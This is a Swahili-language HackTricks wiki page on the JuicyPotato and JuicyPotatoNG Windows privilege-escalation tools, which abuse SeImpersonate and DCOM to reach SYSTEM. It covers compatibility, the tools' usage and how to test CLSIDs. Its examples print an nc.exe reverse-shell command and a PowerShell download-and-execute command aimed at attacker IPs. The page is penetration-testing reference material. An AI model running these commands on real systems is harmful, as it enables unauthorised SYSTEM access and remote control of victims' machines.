# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato ni ya zamani. Kwa kawaida hufanya kazi kwenye matoleo ya Windows hadi Windows 10 1803 / Windows Server 2016. Mabadiliko ya Microsoft yaliyoanza kutolewa kwenye Windows 10 1809 / Server 2019 yalivunja mbinu ya awali. Kwa matoleo hayo na mapya zaidi, zingatia njia mbadala za kisasa kama PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato na nyinginezo. Tazama ukurasa ulio hapa chini kwa chaguo na matumizi yaliyosasishwa.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (kutumia vibaya haki za dhahabu) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Toleo lililoboreshwa la_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, lenye msisimko kidogo, yaani **zana nyingine ya kuongeza upendeleo wa ndani, kutoka akaunti za huduma za Windows hadi NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Unaweza kupakua juicypotato kutoka [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Maelezo mafupi ya uoanifu

- Hufanya kazi kwa uhakika hadi Windows 10 1803 na Windows Server 2016 wakati muktadha wa sasa una SeImpersonatePrivilege au SeAssignPrimaryTokenPrivilege.
- Ilizimwa na hatua za Microsoft za kuimarisha usalama katika Windows 10 1809 / Windows Server 2019 na matoleo ya baadaye. Kwa matoleo hayo, pendelea njia mbadala zilizounganishwa hapo juu.

### Muhtasari <a href="#summary" id="summary"></a>

[**Kutoka kwenye faili la Readme la Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) na [lahaja](https://github.com/decoder-it/lonelypotato) zake hutumia mnyororo wa kuongeza upendeleo unaotegemea [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [huduma](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) ikiwa na msikilizaji wa MiTM kwenye `127.0.0.1:6666` na pale unapokuwa na upendeleo wa `SeImpersonate` au `SeAssignPrimaryToken`. Wakati wa kukagua muundo wa Windows, tuligundua usanidi ambapo `BITS` ilikuwa imezimwa kimakusudi na mlango `6666` ulikuwa unatumika.

Tuliamua kuipa [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) uwezo wa kushambulia: **Karibu Juicy Potato**.

> Kwa maelezo ya nadharia, tazama [Rotten Potato - Kuongeza Upendeleo kutoka Akaunti za Huduma hadi SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) na ufuate mnyororo wa viungo na marejeo.<sup>[[4]](#references)</sup>

Mbali na `BITS`, seva kadhaa za COM zinaweza kutumiwa vibaya. Zinahitaji tu:

1. ziweze kuanzishwa na mtumiaji wa sasa, ambaye kwa kawaida ni “mtumiaji wa huduma” mwenye upendeleo wa kujifanya mtumiaji mwingine
2. zitekeleze kiolesura cha `IMarshal`
3. ziendeshwe kama mtumiaji mwenye upendeleo wa juu (SYSTEM, Administrator, …)

Baada ya majaribio kadhaa, tulipata na kupima orodha pana ya [CLSID zinazovutia](http://ohpe.it/juicy-potato/CLSID/) kwenye matoleo kadhaa ya Windows.

### Maelezo matamu <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato hukuwezesha:<sup>[[1]](#references)</sup>

- **CLSID lengwa** _chagua CLSID yoyote unayotaka._ [_Hapa_](http://ohpe.it/juicy-potato/CLSID/) _unaweza kupata orodha iliyopangwa kulingana na OS._
- **Porti ya kusikiliza ya COM** _fafanua porti ya COM ya kusikiliza unayopendelea (badala ya 6666 iliyowekwa moja kwa moja kwenye msimbo wa marshalled)_
- **Anwani ya IP ya kusikiliza ya COM** _funga seva kwenye IP yoyote_
- **Hali ya kuunda mchakato** _kulingana na ruhusa za mtumiaji aliyeigwa, unaweza kuchagua kati ya:_
  - `CreateProcessWithToken` (inahitaji `SeImpersonate`)
  - `CreateProcessAsUser` (inahitaji `SeAssignPrimaryToken`)
  - `both`
- **Mchakato wa kuzindua** _zindua faili ya kutekelezwa au hati ikiwa unyonyaji wa udhaifu utafaulu_
- **Hoja za mchakato** _geuza kukufaa hoja za mchakato uliozinduliwa_
- **Anwani ya seva ya RPC** _kwa mbinu fiche, unaweza kuthibitisha utambulisho wako kwa seva ya nje ya RPC_
- **Porti ya seva ya RPC** _inafaa ikiwa unataka kuthibitisha utambulisho wako kwa seva ya nje na ngome inazuia porti `135`…_
- **Hali ya JARIBIO** _hasa kwa madhumuni ya majaribio, yaani kujaribu CLSID. Huunda DCOM na kuchapisha mtumiaji wa tokeni. Tazama_ [_hapa kwa majaribio_](http://ohpe.it/juicy-potato/Test/)

### Matumizi <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Mawazo ya mwisho <a href="#final-thoughts" id="final-thoughts"></a>

[**Kutoka kwenye faili ya Readme ya juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Ikiwa mtumiaji ana ruhusa za `SeImpersonate` au `SeAssignPrimaryToken`, basi wewe ni **SYSTEM**.

Karibu haiwezekani kuzuia matumizi mabaya ya Seva hizi zote za COM. Unaweza kufikiria kubadilisha ruhusa za vitu hivi kupitia `DCOMCNFG`, lakini bahati njema—hili litakuwa gumu.

Suluhisho halisi ni kulinda akaunti na programu nyeti zinazoendeshwa chini ya akaunti za `* SERVICE`. Kuzima `DCOM` bila shaka kungezuia unyonyaji huu, lakini kunaweza kuwa na athari kubwa kwa mfumo msingi wa uendeshaji.

Kutoka: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 na kuendelea)

JuicyPotatoNG inarejesha upandishaji wa ndani wa haki za mtumiaji kwa mtindo wa JuicyPotato kwenye Windows za kisasa kwa kuchanganya:<sup>[[2]](#references)</sup>
- Utatuzi wa OXID wa DCOM kuelekea seva ya RPC ya ndani kwenye porti iliyochaguliwa, hivyo kuepuka kisikilizaji cha zamani cha 127.0.0.1:6666 kilichowekwa moja kwa moja kwenye msimbo.
- Hook ya SSPI ya kunasa na kuiga uthibitishaji wa SYSTEM unaoingia bila kuhitaji RpcImpersonateClient, ambayo pia huwezesha CreateProcessAsUser pale ambapo kuna SeAssignPrimaryTokenPrivilege pekee.
- Mbinu za kutimiza masharti ya uanzishaji wa DCOM (kwa mfano, sharti la awali la kuwa kwenye kikundi cha INTERACTIVE unapolenga madarasa ya PrintNotify / ActiveX Installer Service).

Maelezo muhimu (tabia hubadilika kati ya matoleo):<sup>[[2]](#references)</sup>
- Septemba 2022: Mbinu ya awali ilifanya kazi kwenye mifumo inayotumika ya Windows 10/11 na Server kwa kutumia “mbinu ya INTERACTIVE”.
- Sasisho la Januari 2023 kutoka kwa waandishi: Baadaye Microsoft ilizuia mbinu ya INTERACTIVE. CLSID tofauti ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) huwezesha tena unyonyaji, lakini kulingana na chapisho lao hufanya kazi kwenye Windows 11 / Server 2022 pekee.

Matumizi ya msingi (bendera zaidi zinapatikana kwenye usaidizi):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Ikiwa unalenga Windows 10 1809 / Server 2019 ambapo JuicyPotato ya kawaida imeshafanyiwa marekebisho, pendelea njia mbadala zilizounganishwa hapo juu (RoguePotato, PrintSpoofer, EfsPotato/GodPotato, n.k.). NG inaweza kufaa katika hali fulani, kutegemea toleo na hali ya huduma.

## <span class="translation-source-anchor" id="examples"></span>Mifano

Kumbuka: Tembelea [ukurasa huu](https://ohpe.it/juicy-potato/CLSID/) ili kupata orodha ya CLSID za kujaribu.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Pata ganda la nyuma la nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Ganda la nyuma la Powershell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Fungua CMD mpya (ikiwa una ufikiaji wa RDP)

![Ganda la nyuma la Powershell - Fungua CMD mpya (ikiwa una ufikiaji wa RDP): Fungua CMD mpya (ikiwa una ufikiaji wa RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Matatizo ya CLSID

Mara nyingi, CLSID chaguomsingi inayotumiwa na JuicyPotato **haifanyi kazi** na unyonyaji hushindwa. Kwa kawaida, huhitajika majaribio kadhaa ili kupata **CLSID inayofanya kazi**. Ili kupata orodha ya CLSID za kujaribu kwa mfumo mahususi wa uendeshaji, tembelea ukurasa huu:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Kukagua CLSID**

Kwanza, utahitaji baadhi ya faili tekelezi kando na juicypotato.exe.

Pakua [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) na uipakie kwenye kipindi chako cha PS, kisha pakua na utekeleze [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Hati hiyo itaunda orodha ya CLSID zinazoweza kujaribiwa.

Kisha pakua [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(badilisha njia ya orodha ya CLSID na ya faili tekelezi ya juicypotato) na uitekeleze. Itaanza kujaribu kila CLSID, na **nambari ya mlango ikibadilika, hiyo itamaanisha kuwa CLSID imefanya kazi**.

**Kagua** CLSID zinazofanya kazi **kwa kutumia kigezo -c**

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Faili ya README ya Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Kuipa JuicyPotato nafasi nyingine: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Ukurasa wa mradi wa Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Kupandisha Haki kutoka kwa Akaunti za Huduma hadi SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
